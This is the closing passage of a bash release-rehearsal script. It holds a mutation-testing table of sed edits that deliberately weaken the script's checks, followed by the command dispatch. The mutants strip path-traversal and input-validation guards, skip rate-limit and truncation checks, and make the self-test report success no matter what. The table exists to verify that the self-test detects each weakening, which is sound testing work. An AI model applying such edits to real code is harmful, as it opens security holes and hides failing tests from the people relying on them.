cascade_policy_rc_ignored    rehearse.sh         s/ap_policy_applies "\$V" ) \\$/ap_policy_applies "$V"; : ) \\/
cascade_stage_from_clone     rehearse.sh         s/^cascade|ap:preflight|stage_cascade$/cascade|ap:preflight|bash scripts\/cascade-publish.sh --rehearse/
cascade_stage_as_text        rehearse.sh         s/stage_summary|stage_cascade|stage_t2) "\$cmd" ;;/stage_summary|stage_t2) "$cmd" ;;/
ap_policy_fn_renamed         autopilot.sh        s/^ap_policy_applies() {$/ap_policy_judge() {/
ap_cascade_other_receipts    autopilot.sh        /^if run_step cascade; then$/,/^fi$/s/models-t1/models-x/
after_c_mc_is_c              rehearse.sh         s|printf 'export RELEASE_REHEARSAL_MC=%q\\n' "\$h" >> "\$env"|printf 'export RELEASE_REHEARSAL_MC=%q\\n' "$c" >> "$env"|
after_c_main_stays_c         rehearse.sh         s|git -C "\$st/origin.git" fetch -q "\$st/clone" "+refs/rehearsal/bump:refs/heads/main" \|\| return 1|:|
after_c_steps_recorded_on_c  rehearse.sh         s|\*) git -C "\$1/ap/bump" rev-parse HEAD 2>/dev/null \|\| printf '%s' - ;;|*) printf '%s' "$3" ;;|
build_streak_cfg_missing_wf  rehearse.sh         s|s/\^BUILD_WORKFLOW=|s/^BUILD_WORKFLOW_X=|
build_streak_etag_not_sent   rehearse.sh         s|\[ -s "\$cache/build-runs\.etag" \] \&\& \[ -s "\$cache/build-runs\.json" \] \&\& hdr=|false \&\& hdr=|
build_streak_rate_floor_ignored rehearse.sh      /^fetch_build_history() {$/,/^}$/s|rate_ok "\$relpath" \|\| return 2|:|
build_streak_release_path_floor rehearse.sh      s|fetch_build_history "\$cache" "\$hist" "\$relpath" "\$wf" "\$ck"|fetch_build_history "$cache" "$hist" 0 "$wf" "$ck"|
build_streak_jobs_not_cached rehearse.sh         s|if \[ ! -s "\$jf" \]; then|if true; then|
build_streak_jobs_unchecked  rehearse.sh         s|jst=\$(fetch_build_jobs "\$cache" "\$id" "\$att" "\$relpath" "\$ck") \|\| return 2|jst=success|
build_streak_truncated_allowed rehearse.sh       s|elif (\.total_count // 0) > (\.jobs \| length) then error("truncated")|elif false then error("truncated")|
build_streak_retried_counts_green rehearse.sh    /^fetch_build_history() {$/,/^}$/s|success:1)|success:*)|
build_streak_dup_tag_hidden  rehearse.sh         /^fetch_build_history() {$/,/^}$/s|if \[ -n "\${seen\[\$tag\]:-}" \]; then|if false; then|
build_streak_receipt_dropped rehearse.sh         s|printf 'RECEIPT build %s created|printf 'RCPT build %s created|
streak_cache_may_climb       rehearse.sh         s/^    case "\$cache" in \*\.\.\*) die3 .*$/    :/
streak_cache_left_relative   rehearse.sh         s/^    case "\$cache" in \/\*) ;; \*) cache=\$PWD.*$/    :/
lane_cache_may_be_relative   rehearse.sh         s/^    case "\$cache" in \/\*) ;; \*) echo "the cache path.*$/    :/
lane_cache_may_climb         rehearse.sh         s/^    case "\$cache" in \*\.\.\*) echo "the cache path.*$/    :/
lane_run_unchecked           rehearse.sh         s/\[\[ \$2 =~ ^\[0-9\]+\$ \&\& /[[ /
lane_attempt_unchecked       rehearse.sh         s/ \&\& \$3 =~ ^\[0-9\]+\$ \]\]/ ]]/
first_broke_goes_on          rehearse.sh         s/^\(    printf() .*\)|| exit 1; }$/\1|| :; }/
first_broke_ends_any_shell   rehearse.sh         s/\[ "\$BASH_SUBSHELL" != "\$first_broke_depth" \] || //
mutant_survivor_is_ok        rehearse.sh         s/0:\*) printf '  BROKE %-40s SURVIVED/0:*) printf '  ok    %-40s SURVIVED/
mutant_no_row_is_a_kill      rehearse.sh         s/^        \*"  BROKE "\*) row=/        *) row=/
mutant_unanswered_is_green   rehearse.sh         s/then printf '  BROKE %-40s no answer.*; continue; fi$/then pass=$((pass + 1)); answered=$((answered + 1)); continue; fi/
mutant_survivor_tallied_ok   rehearse.sh         s/case \$(cat -- "\$d\/\$i") in "  ok    "\*)/case $(cat -- "$d\/$i") in *)/
mutant_none_is_green         rehearse.sh         s/\[ "\$#" -gt 0 \] \&\& \[ "\$answered"/[ "$answered"/
mutant_total_always_green    rehearse.sh         /^selftest_total() {$/,/^}$/s/^    \[ "\$fail" -eq 0 \]$/    return 0/
MUTANTS
    wait
    mutant_tally "$tmp/ans" "${names[@]}"
}

case "${1:-}" in
    --run) shift; run_night "$@" ;;
    --judge) [ -n "${2:-}" ] || die3 "--judge DIR"; judge "$2" ;;
    --classify) [ $# -ge 3 ] || die3 "--classify TOOL CWD [ARG...]"; t=$2; d=$3; shift 3; wg_classify "$t" "${WG_STATE:-/nonexistent-state}" "$d" "$@" ;;
    --selftest) [ -z "${REHEARSE_FIRST_BROKE:-}" ] || first_broke_ends; selftest ;;
    --streak) shift; streak "$@" ;;
    --pick-c) shift; pick_c "$@" ;;
    --mutants) mutants ;;
    -h|--help) awk 'NR > 1 && /^set -uo pipefail$/ { exit } NR > 1' "$0" ;;
    *) die3 "usage: rehearse.sh --run|--judge|--streak|--pick-c|--classify|--selftest|--mutants (see --help)" ;;
esac
